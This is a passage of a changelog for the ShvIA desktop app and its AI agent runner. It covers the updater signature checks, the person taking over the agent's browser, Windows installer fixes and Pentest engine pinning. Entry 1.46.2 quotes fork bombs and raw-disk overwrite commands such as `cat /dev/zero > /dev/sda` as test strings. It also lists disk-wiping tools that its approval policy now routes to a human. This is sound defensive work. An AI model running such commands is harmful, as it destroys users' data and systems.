  - the build job makes two minisign key pairs for the run, builds A and B with `build-local.ps1 -NoAnna -NoSign
    -SkipGitPull -SkipNpmCi` (the bundler signs, `release-manifest.mjs` writes `release.json`), signs B again with the
    second key, and deletes both private keys before uploading;
  - the rehearse job installs A, points its `server.json` at `https://localhost:8443` (a CA made for the run, trusted in
    `LocalMachine\Root`), and runs three scenarios from A, each asked for from the menu;
- `scripts/updater-rehearsal-server.mjs`, the server: a line-by-line port of SHVIA-WEB's `DesktopUpdateController::show()`
  (204 rules, `?bundle=` choice, unsigned artifacts skipped), serving the artifact and logging every request with the
  reason for its answer;
- `scripts/windows-updater-rehearsal.ps1`, both phases.

A and B carry the rehearsal public key through `TAURI_CONFIG` only: `tauri.conf.json` keeps the production key and the
`ai.shvia.org` endpoint, and the build phase checks they are unchanged. No production key, installer, tag or Release.

**Found by the rehearsal and fixed (`src-tauri/src/updater.rs`, `explicar_falha`):** an update refused by its signature
showed the plugin's own English text in the Portuguese dialog, «Motivo: The signature was created with a different key
than the one provided». It now says the package failed the ShvIA signature check and was discarded without installing
anything, that retrying will not change it, and to tell whoever runs the server. The same text covers every signature
error of the plugin (another key, an undecodable signature, a signature for another version). Before: the scenario-2
screenshot of run 47399999745; after: the same scenario in the next run.

## 1.46.2 - A fork bomb in any spelling and a write onto a raw disk ask as always cards, so Approval Full's floor sees them

SHVIA-WEB's Approval Full tells this runner `auto` and, since its PR of 03/12/2026, asks the person on its own card about a
short list of catastrophic actions (wiping `/` or the home folder, formatting or overwriting a disk, a fork bomb, deleting
the app). The page can only ask about what reaches it. Measured with this policy's `decidirSeguro` on master 1.46.1 (inert
strings, nothing run), five such lines were `allow` at the `auto` level, so no card was emitted:
`:() { :|:& };:`, `bomb(){ bomb|bomb& };bomb`, `cat /dev/zero > /dev/sda`, `cp disk.img /dev/sdb` and
`tee /dev/nvme0n1 < img`. They ran under Auto too, which ADR-032 says asks about every destructive command.

**What changes (`claude-runner/politica.mjs`):**
- a fork bomb is read from the line under any spacing and any function name (only `:(){` was known);
- a redirect onto a raw disk (`>`/`>>` to `/dev/sd…`, `nvme…`, `mmcblk…`, `hd…`, `vd…`, `xvd…`, macOS `disk…`/`rdisk…`) is
  destructive, read from the line like the pipe to a shell;
- `cp`, `mv` and `install` with a raw disk as the last argument, and `tee`, `shred` and `blkdiscard` naming one, are
  destructive; so are `mke2fs`, `newfs*`, `wipefs` and `diskutil erase…`/`zeroDisk`/`randomDisk`/`secureErase`/
  `reformat`/`partitionDisk`.

**Not changed:** every other verdict. Look-alikes stay automatic at `auto` (`echo ok > /dev/null`, `cp a.img b.img`,
`tee out.log`, `ls -l /dev/sda`, a function that does not call itself twice).

**Proof:** `claude-runner/politica.test.mjs`, «a catastrophic line asks as `always` at the auto level…»: 17 lines ask, 7
look-alikes stay automatic. It fails against master 1.46.1's `politica.mjs` on the first line; the policy suites pass
46 of 46. Doc: `docs/funcionalidades.md`.

## 1.46.1 - Measure the takeover through the whole chain, and give the Mac a runbook against the same server

1.46.0's takeover (ADR-054) was measured against a fake ShvIA page that called the bridge directly. Nobody had run it
through the chain a person uses: a message in the app's own window, the real server, a model calling the `navegador`
tool, the page asking the app, the app asking the person.

**New, all under `scripts/`, nothing in the app changes:**
- `medir-assumir-ponta-a-ponta.sh`, one command, which starts and drives the following:
  - a SHVIA-WEB checkout on a throwaway database, with `php -S` behind `frente_chunked.py`, an HTTP/1.1 front with
    chunked bodies like production's nginx;
  - `modelo_falso.py`, a house model that calls the tool the message names and answers with its result, verbatim,
    logging everything it receives;
  - `portal/contador.html`, a field and a click counter that report to the test server;
  - the debug build on Xvnc, driven with xdotool. AT-SPI only finds where a button is.
  - The tray is driven over D-Bus by `bandeja.py`, as a desktop's tray host does.
- `cenarios.py` runs the owner's five scenarios through the chat:
  - a waiting click whose yes does nothing after a takeover;
  - the person's marker reaching nothing;
  - another conversation that can neither command nor hand back;
  - Stop during a wait, and a closed and reopened window;
  - every control with the agent's window in front.
- `scripts/medir-assumir-mac.sh` and `docs/roteiro-assumir-navegador.md`: the same run on a Mac.
  - The Mac reaches the Linux box's server, model and page through `ssh -L`. The installed app points at them for the
    run and gets its own settings back afterwards.
  - Results are read over ssh by `consulta.py`.
- `robo-dialogos.sh` raises a dialog before clicking it, since a window raised later could take its click.

**Measured on Linux/X11, 02/12/2026:** 28 checks of 28. The person's marker was in none of the model's requests, the
database dump or the server's `storage/`. The run found:
- **A stall on the WEB side**, fixed in SHVIA-WEB #810 with a `device_waiting` event every second. During a device
  wait the chat stream went silent, and in about one browser turn of three WebKitGTK held the `device_request` it had
  received, so the dialog appeared only after 180 s.
- **On Linux a consent dialog's modal grab blocks the whole app**: the chat's «Assumir», the menus and the shortcuts.
  The tray still works.

**Not run:** macOS (the runbook is for the Mac session; this machine cannot run it), Windows, Wayland, and a real house
model (the GPU server's Ollama does not answer from this machine).

## 1.46.0 - The person can take over the agent's browser and hand it back, and a yes the agent was waiting for loses its effect

The comparison with OpenClaw and Hermes (item «Assumir o navegador do agente», approved on 30/11/2026), on top of the
agent's own window (1.23.0, ADR-042) and of 1.45.5, which made that window stop counting as one of the app's.

**Before:** the person could always click and type in the agent's window, but nothing paused the agent. On a site
already allowed, `browser.read` and `browser.open` ran with no dialog while the person typed, a 2FA code included. A
«Clicar» given to a dialog that was on screen when the person started using the window still clicked. And another
conversation's agent could navigate the page the person was signing in to.

**Now (ADR-054):**
- **Who holds the window** is a state of the app (`Controle` in `navegador.rs`), with an epoch that moves on every change
  of hands, on a Stop and on a close.
- **While the person holds it**, every browser command answers `pessoa_no_controle` before any dialog or read. A command
  admitted before, a dialog on screen included, is re-checked after the person's answer and before it touches the page,
  so its yes does nothing. «Recusar» is answered as given. A reading that finished after a change of hands is thrown away.
- **Native controls.** The «Navegador do agente» menu (Assumir o controle, CmdOrCtrl+Shift+A; Devolver ao agente,
  CmdOrCtrl+Shift+D), enabled by state, which on Linux and Windows is the agent window's own menu bar; one tray item while
  the window exists. The window's title says «Você está no controle · agente pausado · Devolver: …» while the person
  holds it.
- **The chat shows it** (SHVIA-WEB): `navegadorControle`, `navegadorAssumir`, `navegadorDevolver {sessao, conversa}`,
  `navegadorCancelar {conversa}` and the `navegador_controle` event (`recursos.navegadorControle`). A «Devolver» from an
  older takeover answers `sessao_antiga`; one from another conversation answers `outra_conversa`.
- **One conversation per window:** the page sends the turn's conversation with `aparelho` (fifth argument), and another
  conversation's agent gets `outra_conversa` until the window closes. An older page sends none and works as before.
- **Stop** from the chat voids what is still waiting for that conversation (`cancelado`); another conversation's Stop
  does not.
- **Closing the window** ends the takeover and releases the conversation.
- **Handing back** keeps the site grants, and a click still asks. The pages learn only `janela`, `dono`, `sessao` and
  `conversa`.
- **No raise over a dialog.** A takeover while a consent dialog is on screen leaves the agent's window where it is. The
  first measurement found that raising it covered the dialog, which has no parent, while the dialog's modal grab kept the
  window from taking a click.

**Checked:**
- `cargo test`: 11 new tests of the pure state, plus a ruler on where the fence sits in `abrir`, `ler`, `agir` and
  `executar`. Removing the admission, the reading reset, the takeover number, the cancel's conversation check, the
  post-dialog fence or the reading's mark each turns a test red.
- `scripts/medir-navegador-local.sh`, new scenario `assumir`, against the debug build on Linux/X11: 67 of 67 with the
  other three scenarios. It covers the five commands refused with no dialog, the person typing in the window found by its
  new title, the takeover and the Stop while a click dialog was on screen (the robot clicked «Clicar», and the portal
  received nothing), an old takeover and another conversation refused, Ctrl+Shift+A, Ctrl+Shift+D and Ctrl+W in the agent
  window, and a click after handing back that still asks and lands.
- With the post-dialog fence removed, the portal received the click and the run failed.
- Not run: macOS, Windows, Wayland, the tray (Xvnc has no tray host), and the WEB notice against this app with a real
  model.

## 1.45.9 - Put the installer-path helper after instalar_runner, where the bundle test's source slice does not count it

The previous commit placed `caminho_para_o_interprete` between `script_do_instalador` and `instalar_runner`.
`a_fonte_do_runner_e_procurada_em_mais_de_um_lugar` reads that stretch of source and refuses it past 3,000 bytes, so it
failed at 3,437. The helper now sits after `instalar_runner`; nothing else moved. `cargo test --locked`: 533 passed.

## 1.45.9 - On Windows the app starts a runner installer by a plain path, so the first start and «Instalar runner» install the engines

Found by the second run of `windows-installer.yml` (run 46918061901), the first that started the installed app: on a
clean `windows-latest` runner with Node 22, the app stayed up and WebView2 made its profile, but the first-start install
(ADR-040) failed for both runners: `FalhouAoInstalar { erro: "erro: não consegui copiar o runner: Cannot process argument
because the value of argument \"drive\" is null…" }`, at `install.ps1` line 69, `Join-Path $Dir $f`. The app passed the
installer to Windows PowerShell 5.1 by the path `resource_dir()` gives on Windows, `\\?\C:\Users\…\ShvIA\_up_\…\install.ps1`,
so the script's `$PSScriptRoot` was a verbatim path, which 5.1's `Join-Path` cannot split into a drive. The same two
scripts, started by a plain path a minute later in the same run, installed and answered `--version`. Every Windows build since 1.7.1
has this code (read, not run on each): the first start and the *Instalar runner* button (same `instalar_runner`) could never install the Claude or
Codex engine, so the Code mode's first task on Windows needed someone to run `install.ps1` by hand.

- **`caminho_para_o_interprete`** (`motores.rs`) drops the `\\?\` prefix before the path goes to PowerShell: `\\?\C:\…`
  becomes `C:\…`, `\\?\UNC\server\share\…` becomes `\\server\share\…`. A path that is not verbatim, not valid Unicode,
  or 260 characters or longer without the prefix (the limit the prefix lifts) is left as it is. `instalar_runner` uses it;
  Linux and macOS paths never carry the prefix and do not change.
- **Test:** `the_installer_path_loses_the_verbatim_prefix_powershell_cannot_use` covers the measured path, UNC, the paths
  left alone and the long one, and that `instalar_runner` goes through it. Reversal measured: with the call removed it
  fails. The real proof is the smoke's "installed by the first start" check on the next run of this pull request.
- **The runbook** says 1.44.1 cannot install a runner by itself and what to do there.

## 1.45.9 - The Windows smoke starts the app's own executable, not the anna.exe an older install left beside it

The first run of `windows-installer.yml` (run 46916349419, this pull request) measured on `windows-latest` (Windows Server
2025 build 26100, WebView2 157.0.4341.60, Node 22.23.5): `build-local.ps1 -NoAnna -NoSign -SkipGitPull` under Windows
PowerShell 5.1 built both installers in 5 min 19 s (`ShvIA_1.45.9_x64-setup.exe` 2.4 MB, `.msi` 3.3 MB); the 1.44.1
installer from its Release matched its `.sha256` and installed silently; 1.45.9 installed over it and the uninstall
entry read 1.45.9; both runner installers were in the install (`_up_\claude-runner`, `_up_\codex-runner`), ran under
Windows PowerShell 5.1 the way the button runs them (exit 0) and answered `--version` (claude-runner 1.45.9,
codex-runner 1.8.0).

The "first start" check failed, and the defect was the smoke's: it started "the first .exe besides the uninstaller",
and that was `anna.exe`, which exited 0 after 5 s. The 1.44.1 installer carried an `anna.exe`, and the 1.45.9 installer,
built without one, left it in the folder.

- **The app's executable** is now the one the uninstall entry names as its icon (`DisplayIcon`), with a fallback that
  skips the uninstaller and `anna*`. The executables in the install are listed with size and date.
- **An `anna.exe` the previous install left** is recorded with its `--version` and date: the app looks for an engine
  beside its executable first, so on a machine updated this way the gateway engine runs that older copy.

## 1.45.9 - The Windows runbook records the install, the update and the first Code task, with what is known before the machine

The owner asked on 02/12/2026 for the install, the update and the flow sign in → folder authorization → first read
task to be reproduced on a Windows machine first, with the version and the exact step of any failure.
`docs/roteiro-validacao-windows.md` had a 45-minute pass from source and a report table with no place for either.

- **"What is known before the Windows machine"**, measured or read on 02/12/2026: Releases 1.44.2 to 1.45.8 carry no
  Windows file, so a person installing today gets 1.44.1; production's updater answers `204` to `windows-x86_64` (the
  app's own call, `200` with 1.45.8 for Linux and macOS), so a 1.44.1 install never updates by itself; and no
  shvia-code Release has a Windows `anna`, so the first read task runs on the Claude or Codex engine, whose runners the
  app installs at its first start when Node is on the PATH.
- **"The installer CI builds"**: what `windows-installer.yml` checks, how to download its unsigned test build with
  `gh run download`, how to dispatch a fresh one, and that it never goes to a Release.
- **Section W**, about 20 minutes: a header with the app version, the installer's origin, the Windows build, the
  WebView2 and Node versions; then W1 install 1.44.1, W2 the new installer over it, W3 *Verificar atualizações…*, W4 sign
  in, W5 the runner installed by the first start, W6 *Vincular pasta do projeto*, W7 the first read task (and whether
  it needed «Autorizar esta pasta»), W8 *Parar* with no `node.exe` left. A ❌ is written as the exact step and the first
  error line. A «pasta não autorizada» that survives the dialog is called a defect, with the two files to attach.
- **The report table** starts with W1–W8; building from source becomes optional with the CI installer.

Documentation only; nothing here was run on Windows.

## 1.45.9 - Build the Windows installer on a Windows runner and install it there, as a test build that is never published

The only Windows installer on a Release is the owner's 1.44.1 (26/11/2026); 1.44.2 to 1.45.8 carry Linux and macOS
files only. Production's updater, asked on 02/12/2026 with the app's own call
(`/api/v1/desktop/update/<target>/1.44.1?bundle=nsis`), answers `200` with 1.45.8 to `linux-x86_64` and
`darwin-aarch64` and `204` to `windows-x86_64`, because the latest `release.json` has no `windows` platform. So a
Windows install stays at 1.44.1, and checking a current Windows build needed a Windows machine with Rust, Node and the
MSVC Build Tools. The first time `build-local.ps1` ran on Windows (26/09/2026) it failed twice where no Linux proof
could look (1.7.2, 1.7.3).

- **`.github/workflows/windows-installer.yml`.** On `windows-latest`, it runs this repository's
  `build-local.ps1 -NoAnna -NoSign -SkipGitPull` under Windows PowerShell 5.1, the shell the owner builds in. No
  engine (no shvia-code Release has a Windows `anna`), no certificate (none exists, by decision), no updater key (CI
  has none), so the installers are unsigned and carry no updater artifact. They are uploaded as a workflow artifact
  kept 14 days, never to a Release. It runs on manual dispatch and on pull requests that change `build-local.ps1`, the
  smoke or the workflow. The repository is public, so the runner minutes are not billed.
- **`scripts/windows-installer-smoke.ps1`** (pwsh 7, run by that workflow) does what a person does before signing in:
  downloads the newest Windows installer on a Release and checks it against its `.sha256`, installs it silently
  (NSIS `/S`), installs the new build over it and checks the installed version (the update a Windows person runs by
  hand while the updater offers nothing), checks that both runner installers are inside the install, starts the
  installed app and waits for it to stay up, for the WebView2 profile and for the first-start runner install
  (ADR-040) to leave both runners in `%LOCALAPPDATA%`, then runs each bundled runner installer the way the *Instalar
  runner* button does (Windows PowerShell 5.1, `-NoProfile -NonInteractive -ExecutionPolicy Bypass -File`) and asks
  each runner for `--version`. The other Windows job (`plataformas.yml`) runs the repository's Codex installer under
  pwsh, not the installed copy under 5.1. Every check lands in the job summary and in `result.md`; a failed one
  exits 1 after all the others ran.
- **`docs/build.md`** gets the workflow under CI and says why it is not the release matrix.

Not covered by CI, and why: signing in, authorizing a Code folder and the first Code task need the owner's account and
a person at the window; they are the runbook's new section W (the other 1.45.9 entry). Checked here: `prova:bump`, `prova:doc`,
`prova:dependabot` and the other proofs. No pwsh on this machine, so the smoke script was not parsed here: the first
run of the workflow, on this pull request, is its first execution.

## 1.45.8 - Record the cross-spawn 7.1.2 that Dependabot's #262 merged as it came

Dependabot's #262 (`cross-spawn` 7.0.6 → 7.1.2 in `claude-runner/package-lock.json`) was merged as it was on 01/12/2026,
so it reached master without a version or a CHANGELOG entry, like #243 before 1.43.2. It is recorded here. `cross-spawn`
is an indirect dependency of the runner, pulled by `@modelcontextprotocol/sdk` (`^7.0.5`); nothing else in the lock moved.
Dependabot also regenerated the lock's own `version`, from 1.44.2 to 1.45.5, still behind, because
`scripts/sync-version.mjs` does not carry `claude-runner/package-lock.json` (noted in 1.43.2).

## 1.45.8 - A Linux publish that cannot stage the Pentest engine stops instead of shipping without it

The same hole `anna` had until 1.45.4. On Linux the engine is bundled by default from the release pinned in
`pentest-engine.json`, and when the staging could not get it (no network and nothing cached, or a pin with no asset for
the platform) it warned, exited 0 and the build went on without it, `--publish` included. Until 1.45.6 the pin of the
engine 1.2.58 was held back for exactly this: its Release had only the Mac binary, so a Linux publish would have gone
up with no Pentest behind one warning in a long log.

- `scripts/stage-pentest.mjs --publish`, which only `build-local.sh --publish` passes, turns those absences into a
  build error that names the three ways out: fix the cause, name an engine with `--pentest`, or publish without it on
  purpose with `--no-pentest`, which never runs the script. The stale engine of an earlier build is still removed.
- `--reuse-check --publish` answers "rebuild" (exit 3) when the pin has no asset for the platform, so a bundle without
  the engine is not reused for a publish either; the staging on the rebuild path then refuses before compiling.
- A Mac is not asked: it does not bundle the engine by default (`scripts/pentest-bundling.mjs`), and its publish goes
  on as before. `SHVIA_BUNDLE_PENTEST_ON_MAC=1` makes it bundle the engine, and then the same rule applies.
- `npm run prova:pentest` runs the staging as Linux with `--publish` (404 and no asset: exit 1, the way out named, the
  stale engine removed; the reuse check: 3) and as a Mac (exit 0); `npm run prova:reuso` runs the real
  `can_reuse_build` with and without `PENTEST_PUBLICAR`. Both fail with the script or the wiring of `build-local.sh`
  reverted to 1.45.7.

## 1.45.7 - A Pentest run the person stopped reaches the site as stopped, not crashed

«Parar» ends the engine with SIGINT to its process group, and the engine records an interrupted run as `interrupted`
(its signal handler and its `KeyboardInterrupt` path both write it). The history sync knew `completed`, `stopped` and
`failed` and sent everything else as `crashed`, so every run the person stopped showed on the site as «Ela terminou com
uma falha inesperada», in red. Found by another session on 30/11/2026, read in the code; not reproduced on a screen.

The fix:
- `sync::run_status` decides the status the server receives. A run that this app stopped (the person, or the app
  closing) is `stopped` when the engine wrote `interrupted`, or never got to close its record before the group was
  killed. What the engine had already finished stays `completed` or `failed`.
- Without that memory, an interruption stays `crashed`, as before, matching the site's admin label «Interrompida /
  falha do processo». That covers the operating system ending the engine, and a run stopped as the app closed and
  synced only after a restart. The memory is the in-process run registry (`Run::stopped`), which keeps ended runs;
  it is not written to disk.
- The server's accepted statuses do not change (`running`, `paused`, `completed`, `stopped`, `failed`, `crashed`), and
  the engine is not touched.

Proof: one test runs the status table: stopped here with `interrupted`, `running` or no status, finished before the
stop, and no stop here. Removing the `stopped_here` arm turns it red.

Not measured: a real «Parar» on a running assessment, end to end to the site.

## 1.45.6 - Pin the Pentest engine at 1.2.58, so resuming a completed run keeps its result and its PDF

On 24/11/2026 the owner's run `money-shvia-org_6af7` ended in `finish_scan` at 23:16 UTC (`completed`, with a summary).
A `--resume` the next morning reopened its record before any new work, and that process ended two seconds later. The
run stayed `running` for good, with no summary, and its PDF came out without one. The run was restored by hand.

- **The fix is in the engine.** Fork 1.2.58 (samirhvbr/strix#67) reopens the record on resume only when the run had not
  completed. A completed run keeps its status, end time and results until a new `finish_scan` replaces them.
- **Why the Desktop pins it.** Its «Retomar a mesma execução local» calls the same resume on an ended run, and
  `savePentestReport()` reads the same record.
- **What the pin does.** `pentest-engine.json` moves from 1.2.57 to 1.2.58, with the sha256 and size of each asset of the
  Release `shvia-v1.2.58`. The floor (`PENTEST_MINIMO`) does not move.
- **Assets.** `pentest-aarch64-apple-darwin` was built on the owner's Mac from the tag: 95,383,280 bytes, sha256
  `6891a2ac…`, `--fork-version` 1.2.58. `pentest-x86_64-unknown-linux-gnu` was built on Linux from the same commit
  (`982caf14`): 107,645,896 bytes, sha256 `bb98f5dc…`, attached on 01/12/2026. Each sha256 and size pinned here was
  checked on the file downloaded back from the Release, and both lines are in its `SHA256SUMS`.

Not measured: a real resume of a completed run with the 1.2.58 binary.
## 1.45.5 - The agent's browser window is not one of the app's windows

Since 1.23.0 the agent's browser window (`agente-navegador`, ADR-042), which holds whatever site the agent opened,
counted as one of ShvIA's own windows. `rapida::normais`, which everything that counts or picks those windows asks, left
out only the quick window, and "Diagnóstico" picked from every window. Read in the code, not seen on a screen:

- **"Sobre" and "Diagnóstico" were written into the third-party page.** Both open in the focused window. The agent's
  window gets the app menu bar on Linux and Windows (Tauri gives a window built without a menu the app's), and on macOS
  the global menu acts on it when it is in front. The About modal carries the desktop build and the anna, Pentest,
  Codex and Claude Code versions, and its server-version check asked that site for `/api/v1/version`. The Diagnóstico
  panel carries the server address and the install path. The page's scripts can read both. With no window focused,
  "Diagnóstico" took whichever window its map gave first, which could also be the agent's.
- **The tray, the Dock and a second start could bring up that page in place of ShvIA.** `tray::mostrar` ("Abrir o
  ShvIA", the macOS Dock, `shvia://abrir`) prefers `main`, and with `main` gone it showed the agent's window instead of
  rebuilding ShvIA's. A second start of the app focused the first window of a map with no order, which could be the
  agent's.
- **Closing the last ShvIA window did not hide it in the tray while the agent's window was open.** The count saw two
  windows, so with "fechar mantém rodando" on the window was closed, its page with it (with a Code session open, after
  asking whether to end it), and the next "Abrir o ShvIA" showed the agent's window.

The fix:
- `rapida::normais` leaves out the agent's window as well as the quick window, so the "last window" rule and the
  cleanup of the quick window stop counting it too. The rule is `own_windows`, a function over labels, and `normais`
  applies it to the app's windows. The label is still defined once, in `navegador.rs`; `code_bridge` re-exports it as
  `AGENT_BROWSER_WINDOW`.
- `diagnostico::abrir` picks its window through `normais`, the focused one or else the first, as "Sobre" does. Chosen
  from the quick window's menu bar, it now opens in ShvIA's window, as "Sobre" has since 1.10.0; 1.45.4 opened it in
  the quick window. The quick window is always on top, so it can sit over the panel until it is put away (read in the
  code, not seen).
- **"Sobre" and "Diagnóstico" show the window they pick** before they unminimize and focus it, the order
  `tray::mostrar` uses. The pick can be ShvIA's window hidden in the tray: with "fechar mantém rodando" on, closing the
  last ShvIA window hides it, now also while the agent's window is open. Chosen from the agent's window or the quick
  window, the menu would then write the modal into a window nobody sees, because `set_focus` does nothing on a hidden
  window on any of the three systems (tao 0.37.1): the click would look dead, and the modal would still be there,
  stale, when ShvIA came back. Now ShvIA's window comes back from the tray with the modal.
- **A second start of the app goes through `tray::mostrar`**: `main`, else another ShvIA window, shown even when it is
  hidden in the tray, or `main` rebuilt when there is none. There can be none while the app runs: with "fechar mantém
  rodando" off (the person's choice, or forced off when the tray could not be installed), closing the last ShvIA
  window while the agent's window is open closes that window, the quick window goes with it, and the agent's window
  keeps the app alive. Picking from `normais` alone would find nothing then and bring nothing up. With no window at
  all the instance is still starting, and the handler leaves `main` to `setup`: on Linux and macOS the plugin calls the
  handler from a thread of its own, and building `main` from there would race `setup` for the label.
- One line in ADR-042.

Not changed:
- "Recarregar" and the Linux "Fechar janela" still act on the focused window, the agent's included. They write nothing
  of ShvIA's into it.

Proven on Linux:
- `cargo test --locked`: 531 passed, 0 failed, 4 ignored (the ones that need the screen portal, a live codex-runner and
  a capture capability). The new `rapida::tests::the_agents_browser_and_the_quick_window_are_not_the_apps_windows` runs
  the rule on labels and checks the source: `normais` applies `own_windows`, "Sobre" and "Diagnóstico" pick from
  `normais` and call `show()` before their `eval`, and a second start calls `tray::mostrar`.
- Reversal: the test fails with the rule back to the quick window only (the agent's window comes back in the list), with
  the Diagnóstico picker back at 1.45.4, with "Sobre" picking from `webview_windows()`, with `normais` filtering on its
  own instead of through `own_windows`, with the `show()` taken out of either menu item, and with a second start back
  to the first window of `normais`. Each failure names its cause.
- `cargo clippy --locked --all-targets -- -D warnings` on Linux and on `x86_64-pc-windows-gnu`, both with
  `-A clippy::nonminimal_bool`: clippy 1.96 flags `resume_owner.rs:294`, which is the same on master.

Not measured: no app ran, so no screen shows the modal in ShvIA's window, that window coming back from the tray with it,
or a second start rebuilding `main`. macOS was neither built nor linted here, and Windows only through the GNU
cross-check.

## 1.45.4 - A published Desktop build refuses to ship without anna

The Mac 1.45.0 was published without anna, the Code engine: its app has only `shvia-desktop` and `traffic-capture` in
`Contents/MacOS`, where the 1.43.3, 1.44.1 and 1.44.2 Mac apps also had `anna`. It was built on a Mac with no anna
installed. For a missing anna, `scripts/stage-anna.mjs` printed «anna não encontrado — o app sai SEM o motor
empacotado» and exited 0, `scripts/stage-mac-universal.mjs` then removed any Intel or universal anna without a word, and
`build-local.sh --publish` uploaded the bundle. The warning scrolled by in a long log. `--exigir-ultima` (1.44.1) refused
an anna older than the latest shvia-code Release, but not a missing one, and `--reuse-check` answered «anna in the bundle:
none (no other anna found)» with exit 0, so a publish could also reuse a bundle like that.

- **The staging refuses the absence when publishing.** With `--exigir-ultima`, which only `./build-local.sh --publish`
  passes, finding no anna (`--anna`, then `$SHVIA_ANNA_BIN`, then PATH) exits 1 and names three ways out: install it
  with shvia-code's `install.sh`, name it with `--anna <path>`, or publish without it on purpose with `--no-anna`.
- **A publish does not reuse a bundle with no anna** when none is found either: `--reuse-check --exigir-ultima` answers
  exit 3. `build-local.sh` reuses only on 0 and rebuilds on any other code, and the staging on the rebuild path refuses
  the absence before `tauri build` compiles anything. Exit 0 would have uploaded the bundle. 3 is the mode's documented
  "rebuild, reason on stdout", so the `[reuso]` line says why. The rebuild's preamble still runs first: preflight,
  updater-key check, `npm ci`, `version:sync`, the removal of the old bundle and, on a Mac, the signing setup, which
  stops the build first, with its own message, if its credentials are missing.
- **A Mac publish checks the app that goes up.** `verify_macos_anna` runs in `publish_release` right after the `lipo`
  check and before the `scp`. The `.app` inside the `.app.tar.gz` (or the `.app` when there is no tarball) must have
  `Contents/MacOS/anna`, with `arm64 x86_64` on the universal build, unless `--no-anna`. It covers the reuse path too,
  and would have refused 1.45.0.
- **Unchanged:**
  - a build that is not published still goes on without anna with the same warning, and its `--reuse-check` still
    answers 0;
  - `--no-anna` still skips `stage-anna` and is the deliberate way to publish without the engine;
  - `build-local.ps1` (Windows) has no `--publish` and does not pass the flag;
  - Linux gets the staging and reuse refusals, but no pre-upload check of its packages.
- `docs/build.md`, an update to ADR-021 in `docs/decisoes.md` and the header of `build-local.sh` say a published build
  carries anna.

Proven on Linux, without network (no case reaches the GitHub API, because no anna is found):
- `prova:sem-anna`, with a PATH that reaches no anna:
  - the staging exits 0 without the flag and 1 with it, naming `--anna`, `$SHVIA_ANNA_BIN`, PATH, `install.sh` and
    `--no-anna`;
  - `--reuse-check` answers 0 without the flag and 3 with it, and a publish from a machine with no anna that reuses
    a bundle carrying one still reuses it;
  - `build-local.sh` sets `ANNA_EXIGIR_ULTIMA` on `--publish` and passes it to all four `stage-anna.mjs` calls, the
    two `--reuse-check` and the two staging ones. On Linux nothing else stands between a publish and an upload
    without anna, and the cases above pass the flag by hand;
  - the real `verify_macos_anna`, cut out of `build-local.sh`, runs against a `.app.tar.gz` made by the prova, with a
    stand-in `lipo`. The 1.45.0 app (no anna) and an anna with only the arm64 slice are refused; anna with both slices,
    `--no-anna` and a build off a Mac pass;
  - `publish_release` calls it before the `scp`.
- `prova:reuso`: the real `can_reuse_build`, with no anna in the bundle and a PATH that reaches none, reuses the bundle
  without the flag and rebuilds with it, printing why.
- Reversal: with `scripts/stage-anna.mjs` back at 1.45.3, the three new cases about the refusal fail (exit 0 twice, and
  a reused bundle), and the two about the unchanged local build still pass. `prova:sem-anna` also fails with
  `build-local.sh` back at 1.45.3, with the call removed from `publish_release`, with the check always passing, with
the flag dropped from the two staging calls, with `ANNA_EXIGIR_ULTIMA` never set on `--publish`, and with the reuse
refusal no longer limited to a bundle that has no anna.

Not measured: a real Mac publish. `verify_macos_anna` ran only here, with GNU `tar` and a stand-in `lipo`, never with
the Mac's `tar` and `lipo`, and no build or publish ran.

## 1.45.3 - Land the four dependency updates Dependabot proposed on 30/11/2026

Dependabot opened five PRs on 30/11/2026. Four land here as part of one versioned commit, never as a merge of the PR (the rule
from 1.6.35, `docs/build.md`, "Dependabot"). The fifth, #255 (`etherparse` 0.21.1 in the capture sidecar), already landed in
1.45.2. The changes are the PRs' own files, taken from their branches; outside the app's version lines, each file is
identical to its PR's. No two of the four touch the same file. On the four PRs, the "Provas" job failed only on
RUSTSEC-2026-0596 in `etherparse` 0.21.0, which 1.45.2 fixes.

- **`@anthropic-ai/claude-agent-sdk` 0.3.332 in the Claude runner (#252).** Its changelog (0.3.330 to 0.3.332) changes
  `Query.setPermissionMode()`, `rewindFiles()`, `listSessions()`, `stopTask()`, task notifications and tool result metadata,
  and adds a `system/informational` message and a `PreSkillShellCommand` hook event. The runner calls none of those APIs, and
  its translator keeps only the `init` system message, so the new message is dropped. Measured with 0.3.332 installed:
  `prova:cd` (the real runner and SDK against a local stand-in for the API), `prova:politica` (151 passed), `prova:runner`,
  `prova:runner-version` and `claude-runner/ai-memory.test.mjs` (3 passed).
  - The runner's lockfile keeps its own `version` at 1.44.2: `scripts/sync-version.mjs` does not carry
    `claude-runner/package-lock.json`.
- **`vite` 8.4.0 at the root (#251):** the range in `package.json` and the lock, which drops `@emnapi/*`,
  `@napi-rs/wasm-runtime`, `@tybys/wasm-util` and `tslib` and adds `napi-windows-process-start-time`. `npm run build` passes.
- **`sha2` 0.11.2 in the app (#254)**, in `src-tauri/Cargo.lock` only.
- **`EmbarkStudios/cargo-deny-action` 2.1.4 (#253)**, the pinned commit and its comment in both `cargo deny` steps of
  `.github/workflows/ci.yml`.

## 1.45.2 - Move etherparse to 0.21.1 in the capture sidecar, past RUSTSEC-2026-0596

RustSec published RUSTSEC-2026-0596 on 30/11/2026: etherparse before 0.21.1 can read out of bounds when it iterates over the
IPv6 extension headers of a laxly parsed packet. The capture sidecar (`src-tauri/traffic-capture`) had 0.21.0, so `cargo deny`
failed the "Provas" job of the PR that carries the commit below, and fails master the same way. The sidecar's lock now takes
0.21.1, the file of Dependabot's #255, landed here as part of a versioned commit and not as a merge of that PR (the rule from
1.6.35, `docs/build.md`, "Dependabot"). No advisory exception was added.

Checked: with master's lock the local `cargo deny check advisories` of the sidecar reports RUSTSEC-2026-0596; with this one it
passes, for the sidecar and for the app crate. The sidecar's 23 tests pass, linked against the system libpcap. Whether the
sidecar could reach the affected path was not assessed: the upgrade removes the question.

## 1.45.1 - The folder dialog can open at the project's folder when the page asks to authorize it

On 30/11/2026, on the owner's second Mac, every Code-mode message failed with «pasta não autorizada — escolha a pasta do
projeto pelo botão do app». There, `pastas-autorizadas.json` was `[]` and there were no project bindings: a project's
folder comes from the server, so it exists on every computer of the person, while the fence (F-12) is per computer and
grows only through the native dialog. The refusal was right, but the sentence pointed to a button the page did not show.
shvia-web #788 adds «Autorizar esta pasta» to that error; this release lets it work in one step.

- **`pickFolder(inicio)`:** the dialog opens at that folder when it is one; otherwise, as before, at the last folder
  picked. It only positions the dialog: nothing is authorized until the person confirms a folder in it, the same gesture
  as before.
